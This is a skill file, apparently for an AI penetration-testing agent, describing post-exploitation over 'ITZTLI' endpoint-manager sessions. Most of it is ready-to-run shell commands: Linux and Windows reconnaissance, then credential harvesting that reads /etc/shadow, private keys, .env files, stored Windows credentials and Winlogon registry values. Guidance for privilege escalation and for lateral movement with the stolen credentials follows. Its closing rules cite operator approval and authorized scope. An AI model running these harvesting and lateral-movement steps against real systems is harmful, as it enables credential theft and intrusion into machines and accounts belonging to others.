---
name: itztli-postex
description: Post-exploitation via ITZTLI endpoint manager — use established agent sessions for privesc, lateral movement and loot extraction
offensive: true
phase: [exploitation, lateral-movement, privesc]
tags: [itztli, post-exploitation, lateral, privesc, loot, command-exec]
---
# ITZTLI Post-Exploitation Workflow

## Prerequisites
- ITZTLI endpoint manager configured (`HUITZ_ITZTLI_URL` + `HUITZ_ITZTLI_TOKEN`)
- Agent deployed and connected on at least one target device

## Workflow

### 1. Enumerate Available Sessions
Use `itztli_list_devices` to discover online agents. Note the device IDs, hostnames, OS and tags.

### 2. Situational Awareness (per device)
Run initial reconnaissance commands via `itztli_exec` on each online device:

**Linux/macOS:**
```
id && hostname && uname -a
cat /etc/os-release 2>/dev/null
ip addr show 2>/dev/null || ifconfig
ss -tlnp 2>/dev/null || netstat -tlnp 2>/dev/null
ps aux --sort=-%mem | head -20
cat /etc/passwd
sudo -l 2>/dev/null
find / -perm -4000 -type f 2>/dev/null | head -20
```

**Windows:**
```
whoami /all
systeminfo
ipconfig /all
netstat -an | findstr LISTENING
tasklist /v
net user
net localgroup administrators
```

### 3. Credential Harvesting (Loot)
Look for credentials, tokens and secrets:

**Linux:**
```
find /home /root /opt /var -name '*.env' -o -name '.env*' -o -name 'config.*' -o -name '*.conf' 2>/dev/null | head -30
cat /etc/shadow 2>/dev/null
find / -name 'id_rsa' -o -name '*.pem' -o -name '*.key' 2>/dev/null | head -20
grep -r 'password\|secret\|token\|api_key' /etc/ /opt/ /var/www/ 2>/dev/null | head -30
```

**Windows:**
```
cmdkey /list
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" 2>nul
dir /s /b C:\Users\*password* C:\Users\*.env 2>nul
```

Record every credential/token/secret with `record_loot`.

### 4. Privilege Escalation
Based on OS and situational awareness:
- Linux: check sudo misconfigs, SUID binaries, cron jobs, kernel version for known exploits
- Windows: check service misconfigs, unquoted paths, SeImpersonate, kernel exploits
- Record each step with `record_chain_step`

### 5. Lateral Movement
Use harvested credentials/keys against other in-scope hosts:
- SSH keys → try on other Linux hosts
- Domain credentials → try on Windows hosts
- Database credentials → connect to DB servers
- Cloud tokens → enumerate cloud resources

### 6. Evidence & Reporting
- `record_finding` for each validated vulnerability
- `record_loot` for each credential/token/path
- `record_chain_step` for the full attack chain
- `record_conclusion` for confirmed facts

## Decision Rules
- **Always** poll `itztli_get_result` after `itztli_exec` — commands are async
- **Never** deploy/execute the ITZTLI agent binary without operator approval
- **Never** exfiltrate data outside the authorized scope
- **Always** record_loot for any credential or secret found
- Prioritize: situational awareness → credential harvesting → privesc → lateral movement
